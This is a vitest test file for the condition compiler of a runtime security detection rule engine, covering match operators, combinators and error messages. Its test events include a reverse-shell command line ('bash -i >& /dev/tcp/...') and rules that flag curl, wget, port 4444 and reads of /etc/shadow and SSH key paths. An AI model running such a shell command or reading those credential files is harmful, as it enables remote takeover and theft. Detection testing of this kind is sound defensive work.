import { describe, expect, it } from 'vitest';
import { compileCondition, isPublicIp, OPERATORS, type CompileIssue } from './conditions.js';
import { makeGetter, type EventInput } from './fields.js';

const PROTECTED = new Set(['payments']);

function compile(raw: unknown, aliases: Record<string, string[]> = {}) {
  const issues: CompileIssue[] = [];
  const pred = compileCondition(raw, 'when', { aliases: new Map(Object.entries(aliases)), issues });
  return { pred, issues };
}

/** Compiles a condition that must be valid, and returns a matcher for events. */
function rule(raw: unknown, aliases: Record<string, string[]> = {}) {
  const { pred, issues } = compile(raw, aliases);
  expect(issues).toEqual([]);
  return (event: EventInput) => pred(makeGetter(event, PROTECTED));
}

/** Compiles a condition that must be rejected, and returns its first issue. */
function rejected(raw: unknown, aliases: Record<string, string[]> = {}): CompileIssue {
  const { issues } = compile(raw, aliases);
  expect(issues.length).toBeGreaterThan(0);
  return issues[0]!;
}

describe('operators', () => {
  it('eq: exact match of the same type; missing and other types never match', () => {
    const shell = rule({ field: 'proc_name', op: 'eq', value: 'bash' });
    expect(shell({ proc_name: 'bash' })).toBe(true);
    expect(shell({ proc_name: 'bash2' })).toBe(false);
    expect(shell({})).toBe(false);
    expect(shell({ proc_name: null })).toBe(false);

    const port = rule({ field: 'remote_port', op: 'eq', value: 4444 });
    expect(port({ remote_port: 4444 })).toBe(true);
    // A number compared with a string never matches, even if they look alike.
    expect(port({ remote_port: '4444' as unknown as number })).toBe(false);

    const priv = rule({ field: 'workload_privileged', op: 'eq', value: true });
    expect(priv({ workload_privileged: true })).toBe(true);
    expect(priv({ workload_privileged: false })).toBe(false);
    expect(priv({ workload_privileged: null })).toBe(false);
  });

  it('neq: a different value of the same type; missing never matches', () => {
    const notRoot = rule({ field: 'user_name', op: 'neq', value: 'root' });
    expect(notRoot({ user_name: 'app' })).toBe(true);
    expect(notRoot({ user_name: 'root' })).toBe(false);
    expect(notRoot({})).toBe(false);
  });

  it('in and not_in: list membership; missing matches neither', () => {
    const tools = rule({ field: 'proc_name', op: 'in', value: ['curl', 'wget'] });
    expect(tools({ proc_name: 'curl' })).toBe(true);
    expect(tools({ proc_name: 'cat' })).toBe(false);
    expect(tools({})).toBe(false);

    const ports = rule({ field: 'remote_port', op: 'in', value: [4444, 1337] });
    expect(ports({ remote_port: 1337 })).toBe(true);
    expect(ports({ remote_port: '1337' as unknown as number })).toBe(false);

    const notSsh = rule({ field: 'proc_name', op: 'not_in', value: ['sshd'] });
    expect(notSsh({ proc_name: 'cat' })).toBe(true);
    expect(notSsh({ proc_name: 'sshd' })).toBe(false);
    expect(notSsh({})).toBe(false);
  });

  it('contains: an item in a list, or a substring in text', () => {
    const tag = rule({ field: 'tags', op: 'contains', value: 'shell' });
    expect(tag({ tags: ['container', 'shell'] })).toBe(true);
    expect(tag({ tags: ['shellcode'] })).toBe(false); // list items match whole, not as substrings
    expect(tag({ tags: [] })).toBe(false);
    expect(tag({})).toBe(false);

    const text = rule({ field: 'proc_cmdline', op: 'contains', value: '/dev/tcp/' });
    expect(text({ proc_cmdline: 'bash -i >& /dev/tcp/203.0.113.5/4444' })).toBe(true);
    expect(text({ proc_cmdline: 'ls' })).toBe(false);
  });

  it('prefix: one prefix or any of a list', () => {
    const tmp = rule({ field: 'proc_cmdline', op: 'prefix', value: ['/tmp/', '/dev/shm/'] });
    expect(tmp({ proc_cmdline: '/dev/shm/x --run' })).toBe(true);
    expect(tmp({ proc_cmdline: 'run /tmp/x' })).toBe(false);
    expect(rule({ field: 'image', op: 'prefix', value: 'docker.io/' })({ image: 'docker.io/busybox' })).toBe(true);
  });

  it('glob and in_glob: path patterns, including dot folders', () => {
    const ssh = rule({ field: 'file_path', op: 'glob', value: '/root/.ssh/**' });
    expect(ssh({ file_path: '/root/.ssh/id_rsa' })).toBe(true);
    expect(ssh({ file_path: '/root/.ssh/keys/a' })).toBe(true);
    expect(ssh({ file_path: '/root/.sshx' })).toBe(false);

    const creds = rule({ field: 'file_path', op: 'in_glob', value: ['/etc/shadow', '/home/*/.ssh/**'] });
    expect(creds({ file_path: '/etc/shadow' })).toBe(true);
    expect(creds({ file_path: '/home/bob/.ssh/authorized_keys' })).toBe(true);
    expect(creds({ file_path: '/home/a/b/.ssh/k' })).toBe(false); // * is one folder only
    expect(creds({ file_path: '/etc/shadow.bak' })).toBe(false);
    expect(creds({})).toBe(false);
  });

  it('exists: true for any present value, false for missing or null', () => {
    const ip = rule({ field: 'remote_ip', op: 'exists' });
    expect(ip({ remote_ip: '10.0.0.1' })).toBe(true);
    expect(ip({ remote_ip: null })).toBe(false);
    expect(ip({})).toBe(false);
    expect(rule({ field: 'remote_port', op: 'exists' })({ remote_port: 0 })).toBe(true);
  });

  it('gt, gte, lt, lte: numeric comparisons at the boundary', () => {
    const e = { remote_port: 1024 };
    expect(rule({ field: 'remote_port', op: 'gt', value: 1024 })(e)).toBe(false);
    expect(rule({ field: 'remote_port', op: 'gte', value: 1024 })(e)).toBe(true);
    expect(rule({ field: 'remote_port', op: 'lt', value: 1024 })(e)).toBe(false);
    expect(rule({ field: 'remote_port', op: 'lte', value: 1024 })(e)).toBe(true);
    expect(rule({ field: 'remote_port', op: 'gt', value: 1 })({})).toBe(false);
    expect(rule({ field: 'remote_port', op: 'gt', value: 1 })({ remote_port: '5' as unknown as number })).toBe(false);
  });

  it('is_public_ip: matches only valid public addresses', () => {
    const pub = rule({ field: 'remote_ip', op: 'is_public_ip' });
    expect(pub({ remote_ip: '8.8.8.8' })).toBe(true);
    expect(pub({ remote_ip: '10.0.0.1' })).toBe(false);
    expect(pub({ remote_ip: 'not-an-ip' })).toBe(false);
    expect(pub({})).toBe(false);
  });

  it('in_cidr: IPv4, IPv6 and IPv4 written in IPv6 form', () => {
    const internal = rule({ field: 'remote_ip', op: 'in_cidr', value: ['10.0.0.0/8', 'fd00::/8'] });
    expect(internal({ remote_ip: '10.1.2.3' })).toBe(true);
    expect(internal({ remote_ip: '::ffff:10.1.2.3' })).toBe(true);
    expect(internal({ remote_ip: 'fd00::5' })).toBe(true);
    expect(internal({ remote_ip: '11.0.0.1' })).toBe(false);
    expect(internal({ remote_ip: 'garbage' })).toBe(false);
  });

  it('every operator above has a test', () => {
    // If an operator is added, this list must grow with a test of its own.
    expect([...OPERATORS].sort()).toEqual(
      ['contains', 'eq', 'exists', 'glob', 'gt', 'gte', 'in', 'in_cidr', 'in_glob', 'is_public_ip', 'lt', 'lte', 'neq', 'not_in', 'prefix'].sort(),
    );
  });
});

describe('combinators and aliases', () => {
  it('all, any and not combine conditions', () => {
    const r = rule({
      all: [
        { field: 'file_path', op: 'eq', value: '/etc/shadow' },
        { not: { field: 'proc_name', op: 'in', value: ['sshd'] } },
        { any: [{ field: 'user_name', op: 'eq', value: 'root' }, { field: 'namespace_protected', op: 'eq', value: true }] },
      ],
    });
    expect(r({ file_path: '/etc/shadow', proc_name: 'cat', user_name: 'root' })).toBe(true);
    expect(r({ file_path: '/etc/shadow', proc_name: 'cat', user_name: 'app', namespace: 'payments' })).toBe(true);
    expect(r({ file_path: '/etc/shadow', proc_name: 'sshd', user_name: 'root' })).toBe(false);
    expect(r({ file_path: '/etc/shadow', proc_name: 'cat', user_name: 'app', namespace: 'batch' })).toBe(false);
  });

  it('not around a missing field is true (the way to say "absent or different")', () => {
    expect(rule({ not: { field: 'proc_name', op: 'in', value: ['sshd'] } })({})).toBe(true);
  });

  it('rule_alias matches the event rule against a named list', () => {
    const r = rule({ rule_alias: 'shell' }, { shell: ['Terminal shell in container', 'Run shell untrusted'] });
    expect(r({ rule: 'Run shell untrusted' })).toBe(true);
    expect(r({ rule: 'Write below etc' })).toBe(false);
  });
});

describe('load-time errors name the field', () => {
  it.each([
    [{ field: 'fle_path', op: 'eq', value: 'x' }, 'when.field', /unknown field "fle_path"/],
    [{ field: 'proc_name', op: 'regex', value: '.*' }, 'when.op', /no regular-expression operator/],
    [{ field: 'proc_name', op: 'equals', value: 'x' }, 'when.op', /unknown operator "equals"/],
    [{ field: 'proc_name', op: 'gt', value: 3 }, 'when.op', /cannot be used on the string field "proc_name"/],
    [{ field: 'remote_port', op: 'eq', value: '4444' }, 'when.value', /must be a number/],
    [{ field: 'remote_port', op: 'in', value: [4444, '1337'] }, 'when.value[1]', /must be a number/],
    [{ field: 'remote_ip', op: 'exists', value: true }, 'when.value', /takes no value/],
    [{ field: 'remote_ip', op: 'in_cidr', value: ['10.0.0.0/33'] }, 'when.value[0]', /not a CIDR range/],
    [{ field: 'file_path', op: 'glob', value: ['/a', '/b'] }, 'when.value', /use in_glob for a list/],
    [{ field: 'file_path', op: 'glob', value: `/${'a'.repeat(300)}` }, 'when.value', /longer than 300/],
    [{ field: 'proc_name', op: 'in', value: [] }, 'when.value', /non-empty list/],
    [{ field: 'proc_name', op: 'eq', value: 'x', vaule: 'y' }, 'when', /unknown key "vaule"/],
    [{ all: [] }, 'when.all', /non-empty list/],
    [{ all: [{ field: 'proc_name', op: 'eq', value: 'x' }], any: [] }, 'when', /must be the only key/],
    [{ rule_alias: 'nope' }, 'when.rule_alias', /unknown alias "nope"/],
    ['just a string', 'when', /must be a condition/],
  ])('%j', (raw, path, message) => {
    const issue = rejected(raw);
    expect(issue.path).toBe(path);
    expect(issue.message).toMatch(message);
  });

  it('nesting is limited to 4 levels', () => {
    const leaf = { field: 'proc_name', op: 'eq', value: 'x' };
    const four = { all: [{ any: [{ not: { all: [leaf] } }] }] };
    expect(compile(four).issues).toEqual([]);
    expect(rejected({ not: four }).message).toMatch(/more than 4 levels/);
  });
});

describe('isPublicIp', () => {
  it.each(['192.0.2.1', '8.8.8.8', '203.0.113.7', '2001:4860:4860::8888'])('%s is public', (ip) => {
    expect(isPublicIp(ip)).toBe(true);
  });
  it.each(['10.0.0.1', '172.16.0.1', '192.168.1.1', '127.0.0.1', '169.254.1.1', '::1', 'fd00::1', 'fe80::1', '::ffff:10.0.0.1', '::ffff:127.0.0.1'])(
    '%s is not public',
    (ip) => {
      expect(isPublicIp(ip)).toBe(false);
    },
  );
  it('an invalid address is not public', () => {
    expect(isPublicIp('')).toBe(false);
    expect(isPublicIp('999.1.1.1')).toBe(false);
  });
});
